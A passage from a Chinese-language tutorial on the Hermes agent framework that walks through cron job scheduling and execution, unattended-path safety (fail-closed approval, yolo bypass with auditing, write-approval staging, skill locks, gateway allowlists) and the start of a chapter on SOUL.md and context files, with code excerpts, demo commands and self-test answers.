真实源码把“人在创建任务时写的字段”和“调度器自己推进的状态字段”严格分开。`cron/job_definition.py` 用一个冻结集合列出所有“作者字段”，合并外部导入的任务记录时只刷新这些字段，调度器拥有的 `next_run_at`、`state`、运行计数等状态保留不动。

```
# ── hermes-agent/cron/job_definition.py（第 22–28 行，文件共 152 行）
JOB_DEFINITION_FIELDS = frozenset({
    "name", "prompt", "skills", "skill", "model", "provider", "base_url",
    "script", "no_agent", "monitor_script", "monitor_url", "context_from",
    "schedule", "schedule_display", "deliver", "origin", "enabled_toolsets", TOOLSETS_DEFAULTED,
    "workdir", "attach_to_session", "reasoning_effort", "failure_deliver",
    "timezone", "grace_minutes", "jitter_seconds", "catch_up", "wrap_response",
})
```

这套划分的意义在于：任务定义可以从 profile 分发包、外部配置或手工 JSON 合并进来，合并过程不会把调度器正在跑的运行状态冲掉。真实 `create_job` 的形参比 mini 丰富得多，除了 `prompt / schedule / name / deliver / skill(s)`，还能钉模型与 provider、挂 `script`（脚本 stdout 注入上下文，或 `no_agent=True` 时脚本本身就是任务）、指定 `attach_to_session`（并入既有会话）、`failure_deliver`（失败结果单独投递）、`timezone / grace_minutes / jitter_seconds / catch_up`（时区、宽限补跑、抖动）等；这些形参的完整清单见 `cron/jobs.py` 的 `create_job` 签名。

对照 mini 版：`CronJob` 只保留教学必需的 `id / name / schedule / prompt / skills / deliver / enabled / next_run / last_run / last_status / run_count`，`model / script / failure_deliver / timezone` 等一概简化掉。读真实源码时要知道，mini 里“任务 = prompt + 技能 + 投递目标”是最小子集，不是完整契约。

声明式 JSON 的工程价值在重启与协作上：任务记录落盘后，进程退出再启动，`CronStore` 直接重载；人可以手动编辑 `jobs.json`，也可以由 profile 分发包、插件或管理界面写入，调度器只认记录里的字段。这与“把定时逻辑写死在代码里”的做法相反——调度规则、prompt、技能、投递目标都是数据，换任务不改循环代码。mini 的 `CronStore.save()` 先写 `.tmp` 再 `replace` 原子替换，真实源码 `save_jobs()` 同样在 store 锁保护下原子落盘，避免中途崩溃留下半份任务文件。

2. 调度解析：相对间隔与 5 段 cron，mini 不支持 `d` 单位。

mini 的 `next_run()` 先尝试相对间隔正则，匹配失败再按 5 段 cron（分 时 日 月 周）逐分钟扫描未来一年内的第一个匹配点。

```
# ── mini_hermes/cron.py（第 42–60 行，文件共 190 行）
def next_run(schedule: str, after: float) -> float:
    """支持 `every:30s|5m|2h` 与标准 5 段 cron（分 时 日 月 周）。"""
    m = _REL.match(schedule.strip())
    if m:
        mult = {"s": 1, "m": 60, "h": 3600}[m.group(2)]
        return after + int(m.group(1)) * mult
    fields = schedule.split()
    if len(fields) != 5:
        raise ValueError(f"无法解析的调度表达式: {schedule!r}")
    sets = [_parse_field(f, lo, hi) for f, (lo, hi) in zip(fields, FIELD_RANGES)]
    base = datetime.fromtimestamp(after, tz=timezone.utc).replace(second=0, microsecond=0) + timedelta(minutes=1)
    limit = base + timedelta(days=366)
    cur = base
    while cur < limit:
        if (cur.minute in sets[0] and cur.hour in sets[1] and cur.day in sets[2]
                and cur.month in sets[3] and (cur.weekday() + 1) % 7 in sets[4]):
            return cur.timestamp()
        cur += timedelta(minutes=1)
    raise ValueError(f"调度表达式一年内无解: {schedule!r}")
```

这里有一条必须写清的口径差异：mini 解析器只支持 `s / m / h` 三个间隔单位，不支持天（`d`）——正则 `^every:(\d+)([smh])$` 根本没有 `d` 分支；真实源码 `cron/jobs.py` 的 `parse_duration()` 支持 `m / h / d / day` 以及裸单位（`hour` 默认 1），并用 `croniter` 校验标准 cron 表达式，还能把 `every monday 9am` 这类自然语言短语转成 5 段 cron。5 段字段的取值范围在 mini 的 `FIELD_RANGES` 里写死：分 0–59、时 0–23、日 1–31、月 1–12、周 0–6（0 为周日）。真实源码另支持一次性任务（ISO 时间戳）、自然语言短语与间隔三类调度，mini 只覆盖间隔与 cron 两类。

3. 触发与执行：tick → fire → 全新 agent → 投递 → 回写状态。

`CronScheduler.tick()` 遍历已启用任务，凡是 `next_run <= now` 的就交给 `fire()`。`fire()` 内部先通过注入的 `make_agent` 工厂新建 agent 实例，再跑一轮 `chat(job.prompt)`；捕获到异常时把异常类型与文本记进 `output`、状态置 `error`，而不是把异常抛给调度循环。

```
# ── mini_hermes/cron.py（第 161–182 行，文件共 190 行）
    def fire(self, job: CronJob, now: float | None = None) -> CronFire:
        now = self.now() if now is None else now
        agent = self.make_agent(job=job)          # 全新 AIAgent：new instance, new session, 无历史
        status = "ok"
        try:
            output = agent.chat(job.prompt)
        except Exception as exc:
            output, status = f"{type(exc).__name__}: {exc}", "error"
        target = job.deliver
        if self.deliver_fn is not None and target != "local":
            self.deliver_fn(target, output)
        self.deliveries.append({"target": target, "text": output})
        job.last_run = now
        job.last_status = status
        job.run_count += 1
        job.next_run = next_run(job.schedule, now)
        self.store.save()
        fire = CronFire(job_id=job.id, name=job.name, fired_at=now, session_id=agent.session_id, status=status,
                        output=output, delivered_to=target, history_len=len(agent.messages),
                        iterations=agent.iteration_budget.used, next_run=job.next_run)
        self.fires.append(fire)
        return fire
```

逐段看这段代码的机制要点：

- 全新实例、新会话：`agent = self.make_agent(job=job)` 每次都是新对象，`agent.session_id` 也是新生成的；快照里 `history_len` 恒为 2（一条 user + 一条 assistant），两次触发的 `session_id` 不同，这就是“无历史回合”的可观测表现。

- 技能注入是任务 prompt 的前缀块：技能正文由 `inject_skills_prompt()` 包成 `<skill name="...">…</skill>` 只读参考块，拼在任务 prompt 之前；它属于本轮 prompt 的一部分，不是系统提示词的缓存前缀（详见第 26 章三层拼装）。

- 投递与投递记录：`deliver` 不是 `local` 时调用注入的 `deliver_fn(target, output)`；无论投递是否走到，`self.deliveries` 都会追加一条 `{target, text}` 记录，`CronFire.delivered_to` 回写目标。

- 状态与计数回写：`last_run`、`last_status`、`run_count`、`next_run` 全部更新后 `self.store.save()` 落盘；下次 `tick` 按新的 `next_run` 判断。

4. 为什么 cron 跑的不是 shell 命令。

系统 shell 定时只负责“到点起一个进程”，进程内做什么、用什么上下文、结果去哪，shell 一概不知。Hermes 的 cron 到点跑的是一次完整 agent 回合：技能按名注入、记忆与会话检索可用、工具注册表与审批管线在位、结果再按任务配置投递到平台会话。真实源码里这条路径被内置 ticker 与外部调度 provider 共用：`cron/scheduler.py` 的 `run_one_job()` 是“执行 → 存输出 → 投递 → 标记”的统一接缝，内置定时器、外部 provider 的 `fire_due`、API 直接触发都经过它；`gateway/cron_fire.py` 处理外部 provider（托管环境的 Chronos/NAS 调度）经控制 socket 打进来的 fire，先验 token、查 ESTOP 急停，再在 detached 线程里认领并执行。`cron/occurrences.py` 负责把调度表达式换算成一个个具体触发时刻（含一次性任务、重复次数、宽限补跑与抖动），`cron/job_definition.py` 则管任务记录在导入与合并时哪些字段可被刷新。mini 把 occurrences、宽限、抖动、外部 worker 交接全部省略，`next_run()` 只算下一个间隔点或下一个 cron 匹配分钟。

```
# ── hermes-agent/gateway/cron_fire.py（第 132–157 行，文件共 246 行）
def _admit(runner: Any, loop: Any, params: dict, profile: Optional[str], received_at: float) -> dict:
    from cron.scheduler_provider import InProcessCronScheduler, provider_claim_fire_kwargs, provider_supports_split_fire
    job_id, token = params.get("job_id"), params.get("token")
    from gateway.run_sessions_only import SESSIONS_ONLY_FIRE_ERROR, runner_sessions_only
    if runner_sessions_only(runner):  # scheduled fires belong to the full gateway; manual Run now stays
        logger.info("cron fire for %s refused: this gateway serves sessions only", job_id)
        return _answer(409, error=SESSIONS_ONLY_FIRE_ERROR, job_id=job_id)
    with _ADMISSIONS.reserve() as handoff:
        provider = _wait_for_scheduler(runner, received_at)
        if provider is None:
            return _answer(503, error="gateway unreachable; retry", job_id=job_id)
        if isinstance(provider, InProcessCronScheduler):
            logger.info("cron fire for %s answered gone: scheduler %s takes no external fires", job_id, provider.name)
            return _answer(200, status="gone", job_id=job_id)
        try:
            claims = provider.verify_fire(token) if isinstance(token, str) and token else None
        except Exception:
            # Fail closed: a crashing verifier must never admit a fire.
            logger.exception("cron fire: verifier crashed; rejecting token")
            claims = None
        if claims is None:
            logger.warning("cron fire: rejected invalid token (control socket, scheduler %s)", provider.name)
            return _answer(401, error="invalid fire token")
        if not job_id or not isinstance(job_id, str):
            return _answer(400, error="missing job_id")
        from agent.estop import check_paused
```

`_admit()` 这段的安全顺序值得记住：先判定会话只读模式（sessions-only 网关拒收定时 fire），预留一条在飞计数；等调度器 bootstrap 就绪；若是内置进程内调度器则回 `gone`（它自己已经会跑）；外部 provider 的 token 验不过直接 401；验崩了也 fail-closed 不放行；再查 ESTOP 急停。mini 把这套认领、心跳、外部 worker 交接全部简化成单次 `fire()`，只保留“触发—执行—回写”骨架。

5. 设计代价：无历史是隔离，也是跨轮失忆。

为什么每次触发不沿用一个常驻 agent、带着上一轮对话继续？好处是明显的：上下文干净、任务之间不串台、某一轮的脏历史不会污染下一轮；但代价同样明显——跨轮记忆不能指望对话历史。本周周报任务不记得上周周报写了什么，要取回旧信息只能靠 `MEMORY.md / USER.md` 有界记忆和 `session_search` 检索历史会话（第 12、13 章）。真实源码还提供了 `attach_to_session` 这类选项，允许任务并入既有会话；mini 未实现，属于“真实工程为长驻场景留的口子”。

失败边界也要分清：mini 里 `agent.chat` 抛异常被捕获并记 `error`，调度循环继续；但投递回调 `deliver_fn` 在 `try` 块之外，若投递本身抛错，mini 会让它冒泡——真实源码有独立的 `failure_deliver` 投递通道与 crash failure 处理（`run_one_job` 里派发失败也要走失败 lane 留痕、开事件），mini 只做到“模型异常不拖垮调度器”，投递失败的降级是简化项。

### 四、动手验证

在 `hermes_agent_tutorial` 目录下运行：

```
python demos\run_all.py --check demo_24
```

或直接跑案例：

```
python demos\demo_24_cron_job.py
```

对照 `outputs/expected/demo_24_cron_job.txt` 的关键输出：

```
- 任务字段: {"deliver": "platform:chat_100", ..., "name": "weekly-report", "next_run": 1700001800.0, "prompt": "生成本周成本周报", "run_count": 0, "schedule": "every:30m", "skills": ["weekly-report"]}
- 首次触发: {"delivered_to": "platform:chat_100", "history_len": 2, "iterations": 1, "name": "weekly-report", "next_run": 1700003600.0, "status": "ok"}
- 本轮投递记录: [["platform:chat_100", "周报已生成：三区成本已汇总。"]]
- 两次触发会话不同: True
- 失败触发状态: error
```

可以看到：初始 `next_run` 是当前时刻 +30 分钟；首次触发后 `next_run` 顺延到再下一个 30 分钟；两轮历史条数都是 2、会话不同；模型崩溃时状态记 `error`，输出前缀为 `RuntimeError: cron 后端崩溃`。

### 五、自测题与答案

1. 一条 cron 任务的哪些字段属于“作者字段”，哪些属于调度器推进字段？

答案：作者字段是创建/导入时写入的 `name / prompt / skills / schedule / deliver / script` 等声明（真实源码见 `JOB_DEFINITION_FIELDS` 冻结集合）；调度器推进字段是 `next_run_at / state / last_status / run_count` 等运行状态。合并外部记录时只刷新作者字段，避免冲掉正在跑的状态（`cron/job_definition.py` 的 `merge_job_definition`）。

2. mini 的调度解析支持哪些单位？为什么 `every:2d` 在 mini 里跑不通？

答案：mini `next_run()` 的间隔正则只认 `s / m / h`，没有 `d` 分支；`every:2d` 会落进 5 段 cron 解析并因字段数不对抛 `ValueError`。真实源码 `parse_duration()` 才支持 `d / day` 与裸单位，并用 `croniter` 校验 cron 表达式。这是 mini 教学简化，不是真实行为。

3. 为什么 cron 每次触发要新建无历史 agent，而不是复用一个常驻实例？

答案：为了任务间上下文隔离，避免上一轮脏历史或错误结论污染下一轮；代价是跨轮不能靠对话历史，必须回到有界记忆与会话检索。真实源码另有 `attach_to_session` 选项允许并入既有会话，mini 未实现。

4. 模型在一轮 cron 执行中崩溃，调度器会怎样？投递失败的边界在 mini 里是什么？

答案：mini `fire()` 捕获异常，`status` 置 `error`、`output` 记异常文本，`run_count` 与 `next_run` 照常回写，调度循环继续处理后续任务。投递回调在 `try` 块之外，mini 未对投递异常做降级；真实源码有 `failure_deliver` 通道与派发失败留痕机制（`cron/scheduler.py` 的 `run_one_job`）。

5. 面试追问：真实工程里外部调度器打来一次 fire，网关为什么要先验 token、查 ESTOP，再认领执行？

答案：控制 socket 是网内私有通道但并非只本机可达；token 验证保证这次触发确实由已配置的 provider 发起，验崩也 fail-closed；ESTOP 急停检查保证全局暂停时不会再拉起新任务；认领（claim）与在飞计数避免重复触发、避免 drain 或缩容时 fire 落进正在关闭的网关。这些都在 `gateway/cron_fire.py` 的 `_admit()` 顺序里，mini 只保留了单次执行骨架。

## 第 25 章 无人值守下的安全边界

本章讲三条“没人在终端前可问审批”的路径——cron 定时触发、gateway 外部消息入口、子代理委派——各自撞上危险命令或写入时怎么办：fail-closed 默认拒绝、技能写入挂起待审、pin/lock 保护技能不被自演化改写、allowlist 与 DM 配对挡住陌生人；并划清审批、锁定、沙箱三者的分工。对应案例 `demos/demo_25_unattended_safety.py`，真实锚点 `gateway/authz_mixin.py`、`tools/skill_lock.py`、`approval/yolo.py`、`approval/write_approval.py`，教学内核 `mini_hermes/approval.py`、`skills.py`、`curator.py`、`gateway.py`。

### 一、本章目标与前置

1. 说清无人值守路径上审批缺口的默认策略：为什么必须 fail-closed（默认拒绝），而不是默认放行。

2. 区分四道防线：入口授权（allowlist/配对）、命令审批（ApprovalPolicy）、技能写入闸（write_approval）、技能锁（pin/lock），各自挡什么、挡不住什么。

3. 建立“审批不是沙箱”的认知：隔离责任在可插拔执行后端，profile 隔离只限制爆炸半径。

前置：第 21 章危险命令审批与工具 hook；第 15 章 Curator 的 stale/archived/pin/lock 生命周期；第 4 章 profile 与 `HERMES_HOME` 隔离。先读 `mini_hermes/approval.py` 的 `ApprovalPolicy` 与 `Decision`。

### 二、术语卡

| 术语 | 一句话定义 | 在本章哪里出现 |
|---|---|---|
| ApprovalPolicy | 审批策略三态：交互可问、`--yolo` 旁路、无人值守；内置危险规则匹配 | `mini_hermes/approval.py` |
| fail-closed（默认拒绝） | 无人可问、无审批回调、锁记录读不出时一律拒绝，而非放行 | `ApprovalPolicy.check()` 的 `unattended_blocked / denied` |
| yolo 旁路 | 跳过审批询问直接放行，但决策仍写审计记录；按会话维度持有 | `Decision.status = yolo_bypass` |
| write_approval（写入闸） | 对 memory / skills 两类跨会话写入挂起待审，不直接落盘 | `mini_hermes/skills.py` 的 `SkillManager.write_approval` |
| locked 技能 | 任何写入路径都拒绝改写的技能，含 yolo、cron、子代理、curator | `SkillLockError`；真实 `tools/skill_lock.py` |
| pinned 技能 | Curator 巡检跳过、不归档的技能，但内容仍可被写入（与 lock 区分） | `CuratorReport.skipped_pinned` |
| allowlist / DM 配对 | 入口侧授权：白名单直接放行；陌生 DM 走配对握手，陌生群聊拒收 | `mini_hermes/gateway.py` 的 `_is_authorized` |
| 执行后端隔离 | 命令跑在 local/容器/远端后端里限制爆炸半径；审批层不提供沙箱 | 第 19 章七种后端，本章作对照 |

### 三、真实源码逐段讲解

1. 无人值守的审批缺口：三态策略与决策顺序。

交互路径上，危险命令可以弹给终端前的人确认；cron、gateway 回调、子代理这三条路径上没有人可问。mini 的 `ApprovalPolicy` 把策略压成三个构造参数：`interactive`（是否有人可问）、`yolo`（是否旁路）、`approver`（审批回调）。决策顺序是：无危险规则 → 直接放行；开了 yolo → 旁路放行；不在交互态 → `unattended_blocked` 拒绝；没配审批回调 → `denied` 拒绝；最后才把命令交给 `approver` 判定。

```
# ── mini_hermes/approval.py（第 52–77 行，文件共 161 行）
class ApprovalPolicy:
    """有规则才问；无人可问时默认拒绝（fail-closed）；--yolo 跳过询问但留下审计记录。"""

    def __init__(self, *, interactive: bool = True, yolo: bool = False,
                 approver: Callable[[str, list[str]], bool] | None = None):
        self.interactive = interactive
        self.yolo = yolo
        self.approver = approver
        self.audit: list[dict[str, Any]] = []

    def check(self, command: str) -> Decision:
        rules = [r.code for r in classify_command(command)]
        if not rules:
            d = Decision(True, "no_rule", decided_by="policy")
        elif self.yolo:
            d = Decision(True, "yolo_bypass", reason="--yolo 跳过审批（审计仍记录）", rules=rules, decided_by="yolo")
        elif not self.interactive:
            d = Decision(False, "unattended_blocked", reason="无人值守路径没有人可以回答审批 → 默认拒绝", rules=rules, decided_by="nobody")
        elif self.approver is None:
            d = Decision(False, "denied", reason="没有配置审批回调 → 默认拒绝", rules=rules, decided_by="nobody")
        else:
            ok = bool(self.approver(command, rules))
            d = Decision(ok, "approved" if ok else "denied", reason="审批人放行" if ok else "审批人拒绝",
                         rules=rules, decided_by="approver")
        self.audit.append({"command": command, "status": d.status, "rules": d.rules})
        return d
```

`Decision.status` 一共五态（五种结局）：`no_rule`（无规则）、`approved`（审批人放行）、`denied`（审批人拒绝或无回调）、`yolo_bypass`（旁路）、`unattended_blocked`（无人可问拒绝）。每条决策都追加进 `self.audit`，yolo 也不例外——旁路的是“询问”，不是“留痕”。这套 fail-closed 取向在真实源码里一致：`approval/gate.py` 是按会话 key 持有的内存旁路集合，`approval/yolo.py` 负责各表面（CLI/TUI/Desktop/网关）把 yolo 状态持久化到会话身份所在的位置，重启后由持久化标志重新武装。

2. `--yolo` 的代价：撤掉兜底，换执行连续性。

yolo 不是“更宽松的审批”，而是直接绕过审批这道防线。它的代价是：一旦命令危险，没有第二道人工闸拦在前面；审计记录只能事后追溯，不能事前阻止。真实源码里 yolo 按会话维度持有，压缩轮转、`/branch` 换会话 id 时旁路也要随会话迁移（`transfer_session_yolo`），否则旧会话花掉的额度会被新会话白捡；frozen 进程级 `--yolo` 则全局生效，不可被会话级恢复覆盖。mini 把这套迁移与持久化简化成内存布尔值，只保留“旁路 + 审计留痕”的语义。

3. 技能写入闸：write_approval 挂起，不直接落盘。

第二条防线是针对“agent 自己改自己技能/记忆”的写入闸。真实 `approval/write_approval.py` 把写入按子系统分两类：memory（`MEMORY.md / USER.md`）与 skills（`SKILL.md` 及其文件）；无论写入来自前台回合还是后台复盘 fork，都过同一道闸。`false`（默认）自由写；`true` 时绝不直接提交：交互 CLI 里内联询问，其余路径把写入 staged 到 `<HERMES_HOME>/pending/{memory,skills}/<id>.json` 等带外审批。

```
# ── hermes-agent/approval/write_approval.py（第 2–13 行，文件共 448 行）
"""Write-approval gate + pending store for memory and skill writes.

A per-subsystem boolean ``write_approval`` gates the agent's cross-session writes —
**memory** (MEMORY.md / USER.md) and **skills** (SKILL.md + files) — from either
origin (**foreground** turn or **background_review** fork). The gate is enforced
by the subsystem tools that own these writes (``memory``, ``skill_manage``);
the generic file tools (``write_file``/``patch``) do not consult it (#60440
tracks closing that gap). ``false`` (default) writes freely; ``true`` never
commits directly: it prompts inline (memory, interactive CLI only) or **stages**
the write under
``<HERMES_HOME>/pending/{memory,skills}/<id>.json`` for out-of-band review.
"""
```

mini 侧对应 `SkillManager._stage_or_write()`：`write_approval=True` 时写入进入 `pending` 字典，返回 `status="pending"`；待审批项在批准前不进索引，`index_block()` 里看不到这条技能。注意真实源码明确记载了一条已知缺口：通用文件工具（`write_file / patch`）目前不走这道闸，#60440 跟踪收口——也就是说 write_approval 挡住的是 `memory / skill_manage` 子系统工具，不挡任意文件写。

4. 技能锁：locked 对所有写入路径拒绝，无人值守也绕不过。

第三条防线是技能内容锁。真实 `tools/skill_lock.py` 的文档把覆盖范围写得很死：技能被 lock 之后，`skill_manage` 拒绝一切变更动作，`write_file / patch` 拒绝技能目录内的任意路径，`terminal` 拒绝往那里写的命令；锁记录文件本身同样受保护，agent 也不能自己执行 `hermes curator unlock`。

```
# ── hermes-agent/tools/skill_lock.py（第 1–13 行，文件共 472 行）
"""User skill locks, enforced on every agent write path.

``hermes curator lock <skill>`` (or the Desktop lock switch) records ``locked: true`` beside
``pinned`` in the profile's ``skills/.usage.json``. While a skill is locked the agent cannot change
it: ``skill_manage`` refuses every mutating action, ``write_file``/``patch`` refuse any path inside
the skill's directory, and ``terminal`` refuses commands that write there. The lock record itself
is protected the same way, and the agent cannot run ``hermes curator unlock``. The user's own edits
(Desktop editor, their own editor, the CLI) are not gated.

The terminal check reads the command's write targets (redirections, tee, cp/mv/rm/sed -i and
friends, git in the skill's tree, ``cd`` into it, inline interpreter code naming it). It is a
policy check, not a sandbox: a script that writes there through its own logic is not seen.
"""
```

mini 侧 `_check_lock()` 在 `create / patch` 入口抛 `SkillLockError`，错误消息明确写“含 --yolo、cron、子代理与 curator”。Curator 巡检时同样跳过 locked、pinned 与非 agent 自写（bundled/hub）技能，`deleted` 列表恒为空——Curator 从不自动删除（第 15 章）。这里要分清 pin 与 lock：pin 只是“别归档我”，内容仍可被写入；lock 是“谁都别改我”，Curator 对两者分别记 `skipped_pinned / skipped_locked / skipped_immutable`。

5. 入口授权：allowlist 与 DM 配对挡住陌生人。

第四条防线在消息入口。真实 `gateway/authz_mixin.py` 按 `dm_policy / group_policy` 分 `open / allowlist / disabled / pairing` 几档；未授权 DM 的行为可以是 `pair`（发配对码握手）、`ignore`（静默丢弃）或 `decline`。一旦配置了白名单，默认不再给陌生人喷配对码——既降噪，也避免泄露存在性。

```
# ── hermes-agent/gateway/authz_mixin.py（第 1013–1018 行，文件共 1055 行）
    def _get_unauthorized_dm_behavior(self, platform: Optional[Platform], *, profile: Optional[str] = None) -> str:
        """How unauthorized DMs are handled ("pair" / "ignore" / "decline") for a platform.

        Order: explicit per-platform config; Email → "ignore" (inboxes hold arbitrary mail); explicit
        non-default global; adapter dm_policy (pairing → "pair", allowlist/disabled → "ignore"); any
        configured allowlist → "ignore" (spamming unknown contacts with codes is noisy and leaks); else "pair".
```

mini 的 `GatewayRunner` 把这套简化成：白名单按 `platform:user_id` 或 `platform:chat_id` 命中；未授权 DM 生成配对码回发、进入 `pending_pairing`；未授权群聊直接 `denied`；hook 还可以在授权前把消息 `drop` 掉（见 `mini_hermes/gateway.py` 的 `handle()` 授权段）。

6. 审批、锁定、沙箱各管什么。

| 防线 | 管什么 | 边界（挡不住什么） |
|---|---|---|
| 命令审批 ApprovalPolicy | 终端类危险命令执行前的人工/策略确认 | 不提供隔离；脚本内部的写操作策略看不见 |
| 技能锁 lock | 技能内容不被 agent / cron / 子代理 / curator 改写或归档 | 只锁技能目录；锁记录读不出时 fail-closed 全拒 |
| 写入闸 write_approval | memory/skills 跨会话写入挂起待审 | 通用文件工具当前不过闸（真实源码已知缺口） |
| 执行后端隔离 | 命令在 local/容器/远端后端里跑，限制爆炸半径 | 隔离能力由后端提供，审批层不替它做沙箱 |

对照 Codex CLI 一类编码终端：OS 级沙箱由执行环境本身提供；Hermes 的取向是把隔离交给可插拔执行后端（第 19 章 local/Docker/SSH/Daytona/Modal 等），审批层只挡命令、不造沙箱。profile 隔离则把每个 `HERMES_HOME` 的配置、记忆、会话、技能分开，限制单个失控任务的爆炸半径，但同一 profile 内的后端仍共享同一执行环境。

把三条无人路径再串一遍：cron 到点自己起回合，没有人在终端前；gateway 把外部消息转成回合，提问对象可能是陌生人；子代理由父代理委派，隔离上下文里同样没有可问的人。三条路径撞上危险命令时都走同一套 `ApprovalPolicy`，撞上技能/记忆写入时都过同一道 write_approval，受保护技能在三条路径上都被 lock 拒绝。profile 是最后一道边界：把敏感任务放进独立 profile、配独立后端与白名单，即使某条路径失守，影响也被限制在那个 `HERMES_HOME` 与其后端之内；它不替代审批与沙箱，只是缩小爆炸半径的部署层手段。

7. 设计代价：fail-closed 会误伤合法自动化。

无人值守默认拒绝是安全取舍：宁可挡住一条本来合法的定时命令，也不放行一条未确认的危险命令。代价是自动化流程必须显式配置审批回调、白名单与后端隔离，否则 cron 任务一碰到危险命令就被卡停。另一个容易被忽略的代价是：审批策略只看命令文本，`skill_lock` 文档明说“脚本通过自身逻辑写向那里”是策略检查看不见的——这正是隔离必须下沉到执行后端的原因，审批补不上这个缺口。

### 四、动手验证

在 `hermes_agent_tutorial` 目录下运行：

```
python demos\run_all.py --check demo_25
```

或直接跑案例：

```
python demos\demo_25_unattended_safety.py
```

对照 `outputs/expected/demo_25_unattended_safety.txt`：

```
- 交互 + 审批人放行: approved(approver):sudo 审批人放行
- 无人值守（没有人可问）: unattended_blocked(nobody):sudo 无人值守路径没有人可以回答审批 → 默认拒绝
- --yolo 跳过询问: yolo_bypass(yolo):sudo --yolo 跳过审批（审计仍记录）
- 白名单放行: reply / 陌生 DM: pairing / 陌生群聊拒收: denied / hook 丢弃: hooked
- skipped_locked: ['core-report'] / skipped_pinned: ['pinned-one'] / skipped_immutable: ['bundled-one'] / deleted（恒为空）: []
- 挂起状态: pending
```

同一命令 `sudo apt install helper` 在五种策略下结局不同：交互放行、交互拒绝、无人值守 blocked、yolo 旁路、无回调 denied；locked 技能的 patch 被 `SkillLockError` 拒绝；Curator 巡检跳过三类受保护技能且从不删除。

### 五、自测题与答案

1. 无人值守路径上遇到危险命令，默认策略是什么？为什么不能默认放行？

答案：fail-closed，默认拒绝（`unattended_blocked`）。cron/网关/子代理路径上没有终端前的人可问，默认放行等于撤掉人工兜底；真实源码 `ApprovalPolicy` 决策顺序里，非交互态与无回调都落到拒绝分支，决策进审计。

2. write_approval 挂起的写入在批准前能不能被索引命中？

答案：不能。mini `SkillManager` 把待审批项留在 `pending`，未批准不 `scan()` 进注册表，`index_block()` 看不到；真实源码写入 staged 到 `pending/{memory,skills}/<id>.json` 等带外审批。注意通用 `write_file / patch` 当前不过这道闸（#60440）。

3. pin 和 lock 有什么区别？Curator 对两者分别怎么处理？

答案：pin 只表示“不要归档”，内容仍可写；lock 表示任何写入路径都拒绝。Curator 巡检跳过 pinned（`skipped_pinned`）、locked（`skipped_locked`）与 bundled/hub 不可变技能（`skipped_immutable`），且 `deleted` 恒为空。

4. allowlist 配置之后，为什么默认不再给陌生 DM 发配对码？

答案：白名单表示所有者已刻意收敛访问范围；再给陌生人喷配对码既噪声大，也会泄露机器人存在性。真实 `authz_mixin` 里配置了白名单时未授权 DM 默认 `ignore`；只有 pairing 策略才回发配对码握手（`gateway/authz_mixin.py` 的 `_get_unauthorized_dm_behavior`）。

5. 面试追问：审批层为什么不能替代沙箱？Hermes 把隔离放在哪一层？

答案：审批只做命令文本策略匹配，脚本经自身逻辑、解释器或间接路径写向受保护目录时策略看不见；`skill_lock` 文档明确这是政策检查而非沙箱。Hermes 把隔离下沉到可插拔执行后端（local/容器/远端），profile 隔离限制单 `HERMES_HOME` 爆炸半径，审批、锁、写入闸只管“能不能做/能不能改”，不替后端造隔离。

## 第 26 章 SOUL.md、上下文文件与多平台表达

本章讲五份“会变的文件”的边界：`SOUL.md`（身份个性）、`AGENTS.md` 与 `.hermes.md`（仓库/项目约定）、`MEMORY.md / USER.md`（运行时记忆与画像）；`PersonaBundle` 如何把它们装配进 stable/context/volatile 三层；以及同一回合事件为什么在 CLI 与聊天平台是两套渲染、内核 persona 又为什么不感知平台。对应案例 `demos/demo_26_soul_persona.py`，真实锚点 `agent/prompt_builder.py`、`agent/system_prompt.py`、`agent/display.py`，教学内核 `mini_hermes/persona.py`、`prompt.py`、`callbacks.py`。

### 一、本章目标与前置

1. 说清五份文件谁写、何时变、进 prompt 哪一层、是否会打破上游前缀缓存。

2. 掌握上下文文件收集规则：向上到 git 根、`.hermes.md` 优先替代同目录 `AGENTS.md`。

3. 理解“平台差异止于入口与展示层”：内核身份与人格不感知 CLI 还是聊天。

前置：第 10 章 prompt 三层拼装与缓存断点；第 12 章有界记忆；第 2 章网关入口适配器。先读 `mini_hermes/persona.py` 的 `FILE_BOUNDARIES`、`load_context_files`、`PersonaBundle`。

### 二、术语卡

| 术语 | 一句话定义 | 在本章哪里出现 |
|---|---|---|
| SOUL.md | 用户手写的身份与个性描述，很少变，进 stable 层 | `load_soul()` 读取 |
| AGENTS.md | 仓库维护者写的项目约定，随提交变，进 context 层 | `load_context_files()` 收集 |
| .hermes.md | 项目级 Hermes 专属规则；同目录优先于 AGENTS.md | `load_context_files()` 的选择逻辑 |
| PersonaBundle | 人格包：soul 文本 + 上下文文件列表，`apply()` 进三层 prompt | `mini_hermes/persona.py` |
| stable / context / volatile | 三层 prompt：会话期稳定 / 项目上下文 / 记忆画像快照 | `mini_hermes/prompt.py` 的 `PromptTiers` |
| 上下文文件（context files） | 仓库内随 checkout 到达的约定文件，会话开始读一次 | `prompt_builder.py` 的候选扫描器 |
| 渲染器（renderer） | 把同一事件渲染成 CLI spinner 或聊天进度消息的展示函数 | `agent/display.py`；demo 26 两套假渲染器 |

### 三、真实源码逐段讲解

1. 五份文件的边界：谁写、何时变、进哪一层。

mini 的 `FILE_BOUNDARIES` 把五份文件压成一张表，关键字段是 `writer`（谁写）、`changes`（何时变）、`tier`（进哪一层）、`note`（缓存含义）。

```
# ── mini_hermes/persona.py（第 16–22 行，文件共 78 行）
FILE_BOUNDARIES: list[dict[str, str]] = [
    {"file": "SOUL.md", "writer": "用户手写", "changes": "很少变", "tier": "stable", "note": "身份与个性；会话中冻结"},
    {"file": "AGENTS.md", "writer": "仓库维护者", "changes": "随提交变", "tier": "context", "note": "项目约定；会话开始读一次"},
    {"file": ".hermes.md", "writer": "用户/项目", "changes": "偶发", "tier": "context", "note": "项目级 Hermes 专属规则；优先于 AGENTS.md 的同名文件"},
    {"file": "MEMORY.md", "writer": "agent 自己（memory 工具）", "changes": "运行时任意时刻", "tier": "volatile（会话快照）", "note": "有界 2200 字符；写完下个会话生效"},
    {"file": "USER.md", "writer": "agent 自己（memory 工具 target=user）", "changes": "运行时任意时刻", "tier": "volatile（会话快照）", "note": "有界 1375 字符；描述用户偏好"},
]
```

逐层看这张表：

- `SOUL.md` → stable：用户手写、很少变，描述身份与个性。stable 层在会话期字节稳定，是上游前缀缓存的命中基础；放 stable 意味着个性不随每轮对话漂移。

- `AGENTS.md / .hermes.md` → context：仓库维护者或项目写的约定，随提交变；会话开始读一次，进 context 层。context 排在 stable 之后，它的变化不会冲掉 stable 前缀缓存。

